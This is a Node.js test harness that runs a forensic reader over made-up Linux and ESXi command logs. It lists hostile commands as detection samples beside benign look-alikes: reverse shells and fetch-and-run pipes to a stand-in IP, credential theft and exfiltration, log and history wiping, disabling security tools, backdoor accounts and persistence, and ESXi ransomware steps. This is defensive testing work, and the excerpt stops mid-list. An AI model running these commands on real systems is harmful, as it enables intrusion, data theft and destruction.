// Runs docs/evidence/linux.js in Node on made-up Linux and ESXi records and prints what it read, as JSON.
// tests/test_evidence_linux.py reads it. Every name and address is made up, and an attack is only its text in a log.
// Usage: node evidence_linux.js <repo> read      every kind of file, and files that are not one
//        node evidence_linux.js <repo> signs     what each command is taken for, ordinary ones too, and what is hidden
//        node evidence_linux.js <repo> look      opening one file
//        node evidence_linux.js <repo> damaged   cut short, scrambled and hostile files, and pieces of every size
//        node evidence_linux.js <repo> large     long logs, and long commands made to be slow
//        node evidence_linux.js <repo> small     a few lines for each thing that can go wrong
//        node evidence_linux.js <repo> records   wtmp and btmp, whole, cut and scrambled
//        node evidence_linux.js <repo> live      what UAC saw running
//        node evidence_linux.js <repo> journal <folder>   writes one made-up day as auth.log and as a journal
//        node evidence_linux.js <repo> make <folder>   writes the two made-up machines below, for the next one
//        node evidence_linux.js <repo> open <file on disk>=<path it was dropped with> ...   the whole way through the worker
const path = require("path"), fs = require("fs");
const [root, what, ...rest] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "linux.js"));
require(path.resolve(root, "docs", "evidence", "linux.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.linux.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.linux.toString() + ")()")();
const S = "S3CR3T-NEVER-SHOWN", T = Date.parse("2026-03-13T23:41:00Z") / 1000, enc = new TextEncoder(), OUT = "203.0.113.66";
const print = (v) => process.stdout.write(JSON.stringify(v), () => process.exit(0));
const place = (name, folder = "var\\log", more = {}) => ({ path: folder.replace(/\\/g, "/") + "/" + name, folder, name, size: 0, user: "", created: 0, modified: T + 86400, ...more });
const lines = (...l) => enc.encode(l.join("\n") + "\n");

// What is worth a look, by the sign it is given, and commands of an ordinary day beside it.
const TELL = {
 "wipe": ["rm -rf / --no-preserve-root","rm -rf --no-preserve-root /","dd if=/dev/zero of=/dev/sda bs=1M"],
 "spawn": ["python3 -c 'import pty; pty.spawn(\"/bin/bash\")'","find . -exec /bin/sh \\; -quit","awk 'BEGIN {system(\"/bin/sh\")}'","vim -c ':!/bin/sh'","script -qc /bin/bash /dev/null"],
 "backdated": ["touch -r /bin/ls /usr/lib/systemd/system/x.service","touch -d '2019-01-01' /usr/bin/.x","touch -t 202001010000 /etc/systemd/system/x.service"],
 "esxi-stop": ["esxcli vm process kill --type=force --world-id=12345","vim-cmd vmsvc/power.off 12","esxcli --formatter=csv --format-param=fields==\"WorldID,DisplayName\" vm process list | awk -F ',' '{system(\"esxcli vm process kill -t force -w \" $1)}'","ps | grep vmx | awk '{print $2}' | xargs kill -9","pkill -9 vmx-"],
 "esxi-encrypt": ["./ghettovcb_enc /vmfs/volumes/ds1","/tmp/encrypt /vmfs/volumes/datastore1 20","nohup ./enc -p /vmfs/volumes/ &","./locker --path /vmfs/volumes","./encryptor /vmfs/ -m 10"],
 "esxi-wipe": ["rm -rf /vmfs/volumes/backup/vm01","rm -f /vmfs/volumes/ds1/vm/vm.vmdk","vmkfstools -U /vmfs/volumes/ds1/x.vmdk"],
 "esxi-snapshots": ["vim-cmd vmsvc/snapshot.removeall 4","for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; done"],
 "esxi-package": ["esxcli software acceptance set --level=CommunitySupported","esxcli software vib install -v /tmp/x.vib --no-sig-check","esxcli software vib install --force -d /tmp/a.zip"],
 "esxi-guard": ["esxcli system settings kernel set -s execInstalledOnly -v FALSE","esxcli system settings advanced set -o /User/execInstalledOnly -i 0","esxcli network firewall unload","esxcli network firewall set --enabled false","esxcli network firewall set --default-action true","esxcli system auditrecords local disable","/etc/init.d/vmsyslogd stop","esxcli system syslog config set --loghost=''"],
 "esxi-open": ["vim-cmd hostsvc/enable_ssh","vim-cmd hostsvc/start_ssh","/etc/init.d/SSH start"],
 "esxi-note": ["cat /tmp/note.html > /usr/lib/vmware/hostd/docroot/ui/index.html","cp note.html /usr/lib/vmware/hostd/docroot/index.html"],
 "esxi-list": ["esxcli vm process list","vim-cmd vmsvc/getallvms"],
 "reverse": ["/usr/bin/helper -lvp 9001 -e /bin/bash","/opt/x/syncd -nlvp9001 -e /bin/sh","helper -l -p 9001 --exec /bin/bash","ncat --listen 9001 --sh-exec /bin/sh","./helper 203.0.113.66 4444 -e /bin/sh","helper -e /bin/bash 203.0.113.66 443","bash -i >& /dev/tcp/203.0.113.66/443 0>&1","nc -e /bin/sh 203.0.113.66 4444","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.66 4444 >/tmp/f","python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.66\",9001));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'","perl -e 'use Socket;$i=\"203.0.113.66\";socket(S,PF_INET,SOCK_STREAM,6);open(STDIN,\">&S\");exec(\"/bin/sh -i\");'","socat exec:'bash -li',pty tcp:203.0.113.66:4444","exec 5<>/dev/tcp/203.0.113.66/4444","php -r '$s=fsockopen(\"203.0.113.66\",4444);exec(\"sh <&3\");'","ncat 203.0.113.66 443 -c bash"],
 "coded": ["python3 -c 'import base64; exec(base64.b64decode(\"aWQK\"))'","echo aWQK | base64 -d > /var/www/html/uploads/a.php","python3 -c 'import base64; print(base64.b64decode(\"aWQK\").decode())' | sh","echo Y3VybCBodHRwOi8vZXhhbXBsZS5jb20vYSB8IHNo | base64 -d | bash","bash -c \"$(echo aWQK | base64 --decode)\"","python3 -c 'exec(__import__(\"base64\").b64decode(\"cHJpbnQoMSk=\"))'"],
 "miner": ["pkill -9 kdevtmpfsi; ./xmrig -o 203.0.113.9:3333","./xmrig -o pool.supportxmr.com:443 -u 4A --donate-level 1","/tmp/.x/a -o stratum+tcp://203.0.113.9:3333"],
 "tool": ["./45010","chmod +x 45010","chmod 755 ./45010","gcc -o 45010 a.c","sudo ./45010 -v","gcc 37292.c -o a","gcc -static 1518.c","wget https://www.exploit-db.com/download/40839","searchsploit linux kernel","ls -la; ./linpeas.sh","grep -q x /etc/passwd || linpeas.sh -a","./linpeas.sh -a","/tmp/pspy64","python3 secretsdump.py -just-dc x"],
 "fetch-run": ["curl -s http://203.0.113.66/a.py | python3 -c 'import sys; exec(sys.stdin.read())'","curl http://203.0.113.66/a | sh -c 'cat | sh'","curl -fsSL http://203.0.113.66/a.sh | bash","wget -qO- http://203.0.113.66/a.sh | sudo sh","bash <(curl -s http://203.0.113.66/x)","sh -c \"$(curl -fsSL http://203.0.113.66/x)\"","cd /tmp; wget http://203.0.113.66/k; chmod +x k; ./k"],
 "logs": ["vim /var/log/lastlog","sudo nano /var/log/wtmp","vi /var/log/btmp","journalctl --vacuum-time=0","dd if=/dev/zero of=/var/log/wtmp","mv /var/log/auth.log /dev/null","sed -i '/203.0.113.66/d' /var/log/auth.log 2>/dev/null","find /var/log -type f -delete; find /srv -name '*.gz'","rm -rf /var/log/*","echo > /var/log/auth.log","> /var/log/wtmp","truncate -s 0 /var/log/syslog","cat /dev/null > /var/log/secure","shred -u /var/log/audit/audit.log","sed -i '/203.0.113.66/d' /var/log/auth.log","journalctl --vacuum-time=1s","find /var/log -type f -exec rm {} \\;","rm -f /var/log/shell.log","ln -sf /dev/null /var/log/lastlog","cp /dev/null /var/log/btmp"],
 "creds": ["curl -o /dev/null -F f=@/root/.ssh/id_rsa http://203.0.113.66/","cat ~/.aws/credentials 2>/dev/null","find / -name .netrc -type f -exec cat {} +","cat ~/.bash_history | grep pass > /tmp/loot","cat /etc/shadow","cp /etc/shadow /tmp/s","unshadow /etc/passwd /etc/shadow > h","curl http://169.254.169.254/latest/meta-data/iam/security-credentials/","cat /root/.ssh/id_rsa","cat ~/.aws/credentials","find / -name id_rsa 2>/dev/null"],
 "guard": ["sysctl -w kernel.randomize_va_space=0","sed -i 's/Storage=auto/Storage=none/' /etc/systemd/journald.conf","systemctl stop kesl","systemctl stop auditd && systemctl start nginx","auditctl -D","systemctl stop auditd","systemctl disable --now firewalld","service iptables stop","setenforce 0","sed -i 's/SELINUX=enforcing/SELINUX=disabled/' /etc/selinux/config","auditctl -e 0","auditctl -D","ufw disable","iptables -F","iptables -P INPUT ACCEPT","nft flush ruleset","killall falcon-sensor","apt-get remove -y wazuh-agent","aa-teardown","systemctl stop falcon-sensor.service"],
 "history": ["vim ~/.bash_history","nano /root/.bash_history","vi .zsh_history","export HISTFILE=\"/dev/null\"","unset HISTFILE","export HISTFILE=/dev/null","HISTSIZE=0","export HISTFILESIZE=0","history -c","history -cw","set +o history","rm ~/.bash_history","rm -rf /root/.bash_history","ln -sf /dev/null ~/.bash_history","cat /dev/null > ~/.bash_history","> .bash_history"],
 "root": ["echo 'permit nopass sam' >> /etc/doas.conf","sed -i 's/env_reset/env_reset,timestamp_timeout=-1/' /etc/sudoers","echo 'auth sufficient pam_permit.so' >> /etc/pam.d/sshd","useradd -o -u 0 -g 0 -M sysd","usermod -aG sudo sam","usermod -aG wheel sam","adduser sam sudo","gpasswd -a sam docker","echo 'x:x:0:0:r:/root:/bin/bash' >> /etc/passwd","echo 'sam ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers","echo 'sam ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-x","esxcli system permission set --id=x -r Admin"],
 "account": ["vi /etc/passwd","sudo vim /etc/sudoers","nano /etc/sudoers.d/sam","chsh -s /bin/bash nobody","usermod -s /bin/bash www-data","useradd -m sam","passwd sam","esxcli system account add -i=svc -p=x -c=x","adduser sam"],
 "suid": ["chmod 4755 /tmp/.sh","chmod u+s /usr/bin/find","chmod +s /tmp/bash","setcap cap_setuid+ep /usr/bin/python3"],
 "key": ["echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys","echo ssh-rsa AAAA >> /etc/ssh/keys-root/authorized_keys","curl -o /root/.ssh/authorized_keys http://203.0.113.66/k","cat k.pub | tee -a /root/.ssh/authorized_keys"],
 "stay": ["(crontab -l; echo '* * * * * /tmp/x') | crontab -","crontab /tmp/c","echo '* * * * * root /tmp/x' > /etc/cron.d/x","cp x.service /etc/systemd/system/x.service","echo /lib/x.so > /etc/ld.so.preload","echo 'nohup /tmp/x &' >> ~/.bashrc","echo x >> /etc/rc.local","echo '/bin/x' >> /etc/rc.local.d/local.sh"],
 "locked": ["chattr -ia /etc/passwd","chattr -R -ia /root/.ssh","chattr +i /etc/cron.d/x","chattr -R +ia /tmp/x "],
 "sent": ["curl -d @/etc/passwd http://203.0.113.66/","rclone copy /srv/files remote:x","curl -T /tmp/a.tgz https://transfer.sh/a","curl -F 'file=@/tmp/a.tgz' https://203.0.113.66/u","scp /tmp/a.tgz user@203.0.113.66:/x","aws s3 cp /srv/a.tgz s3://x/"],
 "tunnel": ["iodined -c -P secret1 10.1.1.1 t.example.net","sudo /usr/local/sbin/iodine -f -P secret1 t.example.net","ruby dnscat2.rb example.net","./dnscat --dns server=203.0.113.66,port=53","dns2tcpc -z t.example.net 203.0.113.66","dnstt-server -udp :5300 t.example.net 127.0.0.1:22","yum install iodine","sudo apt-get install -y iodine","kill -9 12; chisel client 203.0.113.66:8000 R:socks","ssh -fNR 9999:127.0.0.1:22 a@203.0.113.66","ssh -D 1080 a@203.0.113.66","./chisel client 203.0.113.66:8080 R:socks","ngrok tcp 22"],
 "module": ["insmod rk.ko","sudo insmod /root/a/x.ko","cd /tmp && insmod ./x.ko a=1"],
 "tmp-run": ["/run/lock/dk86 -d","chmod +x /var/lock/a","LD_PRELOAD=/run/lock/x.so ls","LD_PRELOAD=/tmp/x.so ls","cp /bin/sh /tmp/crond","chmod +x /tmp/a","chmod 755 /dev/shm/x","chmod 777 /tmp/enc","/tmp/a -d","bash /tmp/a.sh","cd /tmp && ./a"],
};
const QUIET = ["lsmod | grep insmod","man insmod","ls -l /run/lock","flock /run/lock/backup.lock /usr/local/bin/backup","flock -n /tmp/backup.lock /usr/local/bin/backup","flock -w 10 /tmp/a.lock -c /usr/local/bin/backup","/usr/bin/flock -n -E 0 /var/tmp/a.lock php /var/www/cron.php","rm -f /var/lock/subsys/crond","cat /run/lock/a.pid","yum info iodine","apt remove iodine","which iodined","cd iodine-0.7.0","systemctl status iodine-server","tar xzf iodine-0.7.0.tar.gz","cat iodine.txt","xterm -l -fs 12 -e /bin/bash","gnome-terminal --working-directory=/srv -e /bin/bash","screen -L -p 10 -e /bin/bash","runuser -l 1000 -c /bin/bash","rsync -avl -e ssh --port 2222 /srv/a sam@10.0.0.4:/srv/","ssh -l sam -p 2222 10.0.0.4","nc -lvp 9001","nc -l 9001 > a.iso","nc -zv 10.0.0.4 443","docker run -p 8080:80 -e SHELL=/bin/bash app","app -l 0.0.0.0 -p 9001 -e /etc/app.sh","kill 45010","./2024","./start.sh 45010","tail -n 45010 a.log","chown sam 45010","chmod 755 releases/45010","less ~/.bash_history","vim docs/bash_history.md","vim /etc/hosts","vim /var/log/syslog","nano /etc/nginx/nginx.conf","less /etc/passwd","vim /srv/etc/passwd.md","gcc main.c -o main","python3 2024.py","tar xf 10001.tar.gz","cat 12345.txt","cp /usr/lib/vmware/hostd/docroot/index.html /tmp/index.bak","echo $LOGO | base64 -d > /var/www/html/logo.png","systemctl stop rsyslog && systemctl start rsyslog","passwd -l root","auditctl -D && augenrules --load","echo \"$X\" | base64 -d > ~/.kube/config","curl -s https://example.com/c -o ~/.kube/config","curl -s http://localhost:8080/status | python3 -m json.tool","curl -s https://example.com/list | perl -ne 'print if /x/'","python3 -c 'import base64,sys; print(base64.b64decode(sys.argv[1]))' aGVsbG8=","sed -i 's#/var/log/app#/srv/log/app#' /etc/app.conf","find /var/log -name '*.gz' -delete","journalctl --vacuum-time=7d","mv /var/log/nginx/access.log /srv/old/","ps aux | egrep 'xmrig|kinsing'","ps aux; grep xmrig /srv/list","chattr -i /etc/resolv.conf","touch -r reference.txt copy.txt","touch -d '1 hour ago' /srv/stamp","sysctl -w kernel.randomize_va_space=2","curl -d @body.json http://localhost:9200/x","echo 'auth required pam_google_authenticator.so' >> /etc/pam.d/sshd","dd if=debian.iso of=/dev/sdb bs=4M","find . -name '*.sh' -exec sh {} +","script -a session.txt","LD_PRELOAD=/usr/lib/libjemalloc.so.2 redis-server","chsh -s /bin/zsh sam","ls -la","cd /var/log","tail -f /var/log/auth.log","less /var/log/syslog","ls -l /etc/shadow","apt update && apt upgrade -y","systemctl restart nginx","systemctl status auditd","systemctl start firewalld","chmod 644 /etc/nginx/nginx.conf","chmod +x deploy.sh","chmod 2775 /srv/share","chmod 1777 /tmp","chmod -R 755 /var/www/html","vim /etc/hosts","crontab -l","crontab -e","curl https://example.com/api","curl -O https://example.com/a.tar.gz","wget https://example.com/a.tar.gz","git clone https://example.com/a.git","history","history | grep ssh","echo hello > out.txt","rm /var/log/nginx/access.log.3.gz","rm -f old.log","find /var/log -name '*.gz' -mtime +30 -delete","journalctl -u nginx","journalctl --vacuum-time=30d","journalctl --vacuum-size=500M","ssh root@10.0.0.4","ssh -p 2222 sam@example.com","scp a.txt sam@10.0.0.4:/tmp/","rsync -av /srv/ backup@10.0.0.5:/srv/","mysqldump shop > /backup/shop.sql","docker ps","docker compose up -d","iptables -L -n","iptables -A INPUT -p tcp --dport 443 -j ACCEPT","ufw allow 443","ufw status","esxcli network firewall ruleset list","esxcli system version get","esxcli software vib list","esxcli software vib update -d /vmfs/volumes/ds1/patch.zip","esxcli network ip interface list","vim-cmd hostsvc/maintenance_mode_enter","ls /vmfs/volumes","ls /tmp","rm /tmp/a.txt","kill 1234","pkill xmrig","grep -r stratum .","apt install clamav","apt remove nano","echo aGVsbG8= | base64 -d","base64 file.bin > file.b64","sudo -i","su -","id root","python3 manage.py runserver","tar czf /backup/www.tgz /var/www","export HISTSIZE=10000","HISTFILESIZE=20000","HISTTIMEFORMAT='%F '","nc -zv 10.0.0.4 22","nc -l 9000","lsattr /etc/passwd","chattr -i /etc/resolv.conf","getent passwd","grep sam /etc/passwd","cat /etc/passwd","passwd -S sam","cat ~/.ssh/id_rsa.pub","ssh-keygen -t ed25519","ssh-copy-id sam@10.0.0.4","cat ~/.ssh/authorized_keys","nano /etc/crontab","aws s3 ls","aws s3 cp s3://x/a.tgz .","rclone listremotes","service ssh restart","echo 1 > /proc/sys/net/ipv4/ip_forward","logger hello","make && sudo make install","npm run build","node server.js","cat a | sh -n","man shred","ps aux | grep sshd","sed -i 's/a/b/' /etc/nginx/nginx.conf"];
// Commands with a password or key in them, and commands that only look as if they had one.
const HIDE = ["echo 'root:"+S+"' | chpasswd","echo root:"+S+" | sudo chpasswd","printf 'a:"+S+"\\n' | /usr/sbin/chpasswd","chpasswd <<< 'root:"+S+"'","useradd -m -p "+S+" sam","usermod --password "+S+" sam","useradd -p '$6$salt$"+S.replace(/-/g,"")+"' sam","openssl passwd -1 "+S,"openssl passwd -6 -salt xy "+S,"sshpass -p "+S+" ssh a@10.0.0.4","sshpass -p"+S+" ssh a@10.0.0.4","mysql -u root -p"+S+" shop","mysqldump -uroot -p'"+S+"' shop","mysql --password="+S,"esxcli system account add -i=x -p="+S+" -c="+S,"esxcli system account set --id=root --password="+S+" --password-confirmation="+S,"esxcli system account add -d x -i x -p "+S+" -c "+S,"curl -u sam:"+S+" https://example.com","curl https://sam:"+S+"@example.com/a","export AWS_SECRET_ACCESS_KEY="+S,"aws configure set aws_secret_access_key "+S,"echo "+S+" | sudo -S id","echo "+S+" | su - root","smbclient //10.0.0.4/x -U sam%"+S,"python3 secretsdump.py corp/sam:"+S+"@10.0.0.4","redis-cli -a "+S+" keys","docker login -u sam -p "+S,"echo "+S+" | docker login --password-stdin","ldapsearch -x -D cn=a -w "+S+" -b dc=x","zip -P "+S+" a.zip b","PGPASSWORD="+S+" psql","mysql -e \"create user a identified by '"+S+"'\"","htpasswd -b /etc/x sam "+S,"wget --password="+S+" ftp://x","curl -H 'Authorization: Bearer "+S+"' https://example.com","hydra -l root -p "+S+" ssh://10.0.0.4","rclone config create x mega user a pass "+S,"net rpc user -U sam%"+S+" -S 10.0.0.4","mount -t cifs //a/b /mnt -o username=a,password="+S,"sudo passwd --stdin sam <<< "+S,"echo "+S+" | passwd --stdin sam","TOKEN="+S+" ./a","git clone https://oauth2:"+S+"@example.com/a.git","kubectl create secret generic a --from-literal=password="+S,"openssl enc -aes-256-cbc -k "+S+" -in a","openssl enc -aes-256-cbc -pass pass:"+S+" -in a","vault login "+S,"mongo -u a -p "+S,"mongosh 'mongodb://a:"+S+"@10.0.0.4/x'","evil-winrm -i 10.0.0.4 -u a -p "+S, "nxc smb 10.0.0.4 -u a -p "+S, "gpg --batch --passphrase "+S+" a.gpg","echo -e \""+S+"\\n"+S+"\" | passwd sam","xfreerdp /u:a /p:"+S+" /v:10.0.0.4","mysql -u root -p "+S.slice(0,0)+"shop","7z a -p"+S+" a.7z b","tar c a | gpg -c --passphrase="+S,"ssh-keygen -N "+S+" -f k"];
const KEEP = ["tar czf - /srv | ssh a@10.0.0.4 'cat > /x'","ls -p /a /b","mkdir -p /srv/x","ssh -p 2222 a@b","docker run -p 80:80 nginx","cp -p a b","zip -r a.zip b","mysql -u root -p shop","useradd -m -s /bin/bash sam","echo hello | tee a","ps -p 12"];
// The same, where the password is "§": into files that keep one, in settings of the shell, and as programs' own options.
const HIDE_MORE = ["iodined -c -P § 10.1.1.1 t.example.net", "iodine -f -P§ t.example.net", "echo 'sam:§' >> /etc/nginx/.htpasswd", "echo sam:§ > /root/.smbcredentials", "echo 'sam:§' | tee -a /etc/squid/passwd", "printf 'sam:§\\n' >> /etc/dovecot/users.passwd", "printf '%s\\n' 'sam * § *' >> /etc/ppp/chap-secrets",
  "echo 'sam * § *' >> /etc/ppp/chap-secrets", "echo '\"sam\" * \"§\" *' | sudo tee -a /etc/ppp/chap-secrets", "echo 'machine example.com login sam password §' >> ~/.netrc", "echo 'machine example.com login sam password §' | tee ~/.netrc", "echo 'db:5432:shop:sam:§' > ~/.pgpass",
  "echo \"*:*:*:sam:§\" >> /root/.pgpass", "tee .htpasswd <<< 'sam:§'", "cat >> .pgpass <<< 'db:5432:shop:sam:§'", "echo sam:§ > creds.txt", "echo 'sam:§' >> passwords.txt",
  "echo '§' > /root/.vault_pass", "echo § > password.txt", "echo -n '§' > /run/secrets/db_password", "echo '§' | tee /etc/ansible/vault-pass", "echo '[mail]:587 sam:§' >> /etc/postfix/sasl_passwd",
  "echo 'sam:§' > /etc/openvpn/auth", "printf 'sam\\n§\\n' > /etc/openvpn/credentials", "echo § > ~/.vnc/passwd", "echo -e 'sam:§' >> .htpasswd", "echo \"sam:§\" >>.htpasswd",
  "sudo sh -c \"echo 'sam:§' >> /etc/nginx/.htpasswd\"", "sudo bash -c 'echo sam:§ > /etc/nginx/.htpasswd'", "echo 'sam:{PLAIN}§' >> /etc/dovecot/passwd", "> .htpasswd echo sam:§", "rclone --password-command \"echo §\" ls a:",
  "rclone --password-command 'echo §' ls a:", "rclone --password-command=\"echo §\" ls a:", "rclone ls a: --password-command \"printf §\"", "restic --password-command \"echo §\" snapshots", "BORG_PASSCOMMAND=\"echo §\" borg list",
  "RCLONE_PASSWORD_COMMAND='echo §' rclone ls a:", "RCLONE_CONFIG_PASS=§ rclone ls a:", "restic -p <(echo §) snapshots", "export DB_PASS=§", "export DBPASS=§",
  "DB_PASS=\"§\" ./a", "SSHPASS=§ sshpass -e ssh a@b", "export GITLAB_PAT=§", "export GH_PAT=§", "setenv PASSWORD §",
  "set -x PASSWORD §", "set -gx API_TOKEN §", "set -Ux FISH_TOKEN '§'", "pw=§", "PW=§ ./a",
  "SECRET_KEY_BASE=§ rails s", "KEYSTORE_PASS=§ x", "REDISCLI_AUTH=§ redis-cli keys", "LDAP_BIND_PW=§ x", "export CREDENTIALS=sam:§",
  "export SMB_CREDS='sam%§'", "curl -su sam:§ https://example.com", "curl -sku sam:§ https://example.com", "curl -b 'session=§' https://e.com", "http -a sam:§ e.com",
  "http --auth sam:§ e.com", "lftp -u sam,§ ftp.e.com", "lftp -e 'x' -u sam,§ sftp://e.com", "ncftpput -u sam -p § h d f", "ncftp -u sam -p § h",
  "httpie --auth=sam:§ e.com", "git config --global user.password §", "git config --global github.token §", "gh auth login --with-token <<< §", "echo § | gh auth login --with-token",
  "npm config set //registry.npmjs.org/:_authToken §", "npm set _authToken §", "twine upload -u a -p § dist/*", "composer config http-basic.repo.e.com a §", "composer config github-oauth.github.com §",
  "composer config --global --auth github-oauth.github.com §", "mysqladmin -u root password '§'", "mysqladmin -u root password §", "mysqladmin -u root -pold password §", "mysql -e \"SET PASSWORD FOR 'root'@'localhost' = PASSWORD('§')\"",
  "mysql -e \"SET PASSWORD FOR 'root'@'localhost' = '§'\"", "mysql -e \"ALTER USER 'root'@'localhost' IDENTIFIED WITH mysql_native_password BY '§'\"", "psql -c \"ALTER USER postgres WITH PASSWORD '§'\"", "psql -c \"create role a with login password '§'\"", "psql -c \"CREATE USER a WITH ENCRYPTED PASSWORD '§';\"",
  "mongo admin --eval 'db.auth(\"a\",\"§\")'", "redis-cli auth §", "redis-cli -h h AUTH §", "redis-cli config set masterauth §", "sqlplus sys/§@orcl as sysdba",
  "sqlplus a/§", "expdp a/§ dumpfile=x", "exp a/§@orcl file=x", "sqlcmd -S h -U sa -P§ -Q x", "isql dsn a §",
  "isql -v dsn a §", "cqlsh -u a -p § h", "mariadb-dump -uroot -p§ x", "rabbitmqctl add_user a §", "rabbitmqctl change_password a §",
  "rabbitmqadmin -u a -p § list", "sqlite3 a \"PRAGMA key='§'\"", "neo4j-admin set-initial-password §", "neo4j-admin dbms set-initial-password §", "cypher-shell -u a -p §",
  "ldappasswd -x -D cn=a -w § -s § uid=b", "ldappasswd -s § uid=b", "ldappasswd -S -a § -x -W uid=b", "slappasswd -s §", "slappasswd -h {SSHA} -s '§'",
  "realm join -U a x <<< '§'", "echo § | realm join -U a x", "kadmin -p a -w § -q 'x'", "adcli join -U a --stdin-password <<< §", "echo -n § | adcli join x --stdin-password",
  "samba-tool user create a §", "samba-tool user create a '§' --x", "ipa-client-install -p a -w §", "wbinfo -a 'a%§'", "wbinfo --authenticate=a%§",
  "smbclient //a/b § -U sam", "smbclient //a/b '§' -U sam", "enum4linux -u a -p § h", "mount.cifs //a/b /mnt -o user=a%§", "mount -t cifs //a/b /mnt -o user=a%§",
  "bloodhound-python -u a -p § -d x", "certipy req -u a@x -p § -ca x", "ldapdomaindump -u 'corp\\\\a' -p § h", "rdesktop -u a -p § h", "rdesktop -u a -p'§' h",
  "kubectl create secret generic a --from-literal=db=§", "kubectl create secret generic a --from-literal='x=§'", "helm registry login x -u a -p §", "docker login -u a --password-stdin <<< '§'", "docker run --env DB_PASS=§ x",
  "echo § | docker secret create db -", "printf '§' | docker secret create db_password -", "skopeo login -u a -p § x", "skopeo copy --src-creds a:§ docker://x docker://y", "skopeo copy --dest-creds=a:§ x y",
  "buildah login -u a -p § x", "crane auth login x -u a -p §", "aws secretsmanager create-secret --name a --secret-string '§'", "aws secretsmanager put-secret-value --secret-id a --secret-string §", "aws ssm put-parameter --name /db/password --value '§' --type SecureString",
  "az keyvault secret set --value § --name b", "az vm user update -u a -p § -n x", "echo -n '§' | gcloud secrets create db --data-file=-", "printf § | gcloud secrets versions add db --data-file=-", "ansible-playbook x.yml -e ansible_become_pass=§",
  "ansible-playbook x.yml --extra-vars 'ansible_become_pass=§'", "ansible-playbook x.yml --extra-vars '{\"ansible_ssh_pass\":\"§\"}'", "ansible-vault encrypt_string '§' --name db", "ansible-vault encrypt_string --name db §", "vault kv put secret/a value=§",
  "vault operator unseal §", "vault unwrap §", "consul acl set-agent-token agent §", "consul kv put a/password §", "doctl auth init -t §",
  "flyctl secrets set X=§", "flyctl secrets set DB_PASS=§", "mc alias set x https://x AKEY §", "mc config host add x https://x AKEY §", "ngrok authtoken §",
  "ngrok config add-authtoken §", "cloudflared service install §", "netbird up --setup-key §", "megacopy -u a -p § -l x", "mega-login a@x §",
  "mega-login a@x '§'", "megaput -u a -p § x", "b2 account authorize kid §", "sentinelctl set-token §", "wg set wg0 peer x preshared-key <(echo §)",
  "echo § | openssl enc -aes-256-cbc -pass stdin -in a", "openssl dgst -sha256 -hmac '§' a", "openssl dgst -sha256 -hmac § a", "zip -rP § a b", "7za x -p'§' a",
  "unrar x -p'§' a", "rar a -hp'§' a b", "pk12util -i a -K § -W §", "steghide embed -cf a -ef b -p §", "steghide extract -sf a -p '§'",
  "veracrypt -p § a", "veracrypt -t -p '§' a", "qpdf --encrypt § § 256 -- a b", "pdftk a output b user_pw §", "pdftk a input_pw § output b",
  "ccrypt -K § a", "ccencrypt -K '§' a", "mcrypt -k § a", "oathtool --totp -b §", "oathtool -b --totp '§'",
  "htpasswd -n -b sam §", "htpasswd -c -b -B /etc/x sam \"§\"", "echo § | htpasswd -i /etc/x sam", "mkpasswd -m sha-512 §", "mkpasswd -m sha-512 '§'",
  "mkpasswd --method=SHA-512 §", "python3 -c 'import crypt; print(crypt.crypt(\"§\", crypt.mksalt()))'", "python -c \"import crypt; print(crypt.crypt('§','\\$6\\$xy'))\"", "perl -e 'print crypt(\"§\",\"ab\")'", "perl -e 'print crypt(\"§\", \"\\$6\\$ab\\$\")'",
  "php -r 'echo password_hash(\"§\", PASSWORD_DEFAULT);'", "php -r \"echo md5('§');\"", "echo -n '§' | md5sum", "grub-mkpasswd-pbkdf2 <<< '§'", "wpa_passphrase MyNet §",
  "wpa_passphrase MyNet '§' > /etc/x", "nmcli dev wifi connect MyNet password §", "nmcli dev wifi connect MyNet password '§'", "nmcli con modify x wifi-sec.psk §", "useradd -mp § sam",
  "usermod -p $(openssl passwd -1 §) sam", "usermod -p `openssl passwd -1 §` sam", "useradd -p $(perl -e 'print crypt(\"§\", \"ab\")') sam", "useradd -p $(python3 -c 'import crypt; print(crypt.crypt(\"§\"))') sam", "yes § | passwd sam",
  "yes '§' | head -2 | passwd sam", "passwd sam <<< \"§\"$'\\n'\"§\"", "echo \"§\" | sudo --stdin id", "echo '§' | sudo -u bob -S id", "newusers <<< 'sam:§:1001:1001::/home/sam:/bin/sh'",
  "echo 'sam:§:1001:1001::/home/sam:/bin/sh' | newusers", "dscl . -passwd /Users/a §", "vncpasswd -f <<< § > ~/.vnc/passwd", "echo § | anydesk --set-password", "teamviewer passwd §",
  "expect -c 'spawn ssh a@b; expect \"assword:\"; send \"§\\r\"; interact'", "expect -c \"spawn ssh a@b; expect \\\"assword:\\\"; send \\\"§\\\\r\\\"; interact\"", "expect -c 'spawn su -; expect \"Password:\"; send -- \"§\\n\"'", "expect -c 'set password \"§\"; spawn ssh a@b'", "expect -c 'set pass §; spawn ssh a@b'",
  "sshuttle -r a:§@h 0/0", "esxcli system account add --id svc --password § --password-confirmation §", "esxcli system account set --id root --password '§' --password-confirmation '§'", "esxcli -s vc -u root -p § system version get", "esxcli -s h -u root -p '§' vm process list",
  "ovftool vi://administrator@vsphere.local:§@vc/x .", "govc about -u 'root:§@h'", "GOVC_URL=root:§@h govc ls", "dir-cli password reset --account a --new '§' --password '§'", "/usr/lib/vmware-vmafd/bin/dir-cli password reset --account a --new § --password x",
  "echo 'password §' >> x.conf", "echo 'rootpw §' >> /etc/openldap/slapd.conf", "sed -i \"s/'DB_PASSWORD', ''/'DB_PASSWORD', '§'/\" wp-config.php", "echo \"define('DB_PASSWORD', '§');\" >> wp-config.php", "drush user:password admin '§'",
  "swaks -au a -ap § --to x", "sendemail -f a -t b -s h -xu a -xp §", "mutt -e 'set smtp_pass=\"§\"'", "snmpwalk -v2c -c § h", "snmpwalk -v 2c -c '§' h",
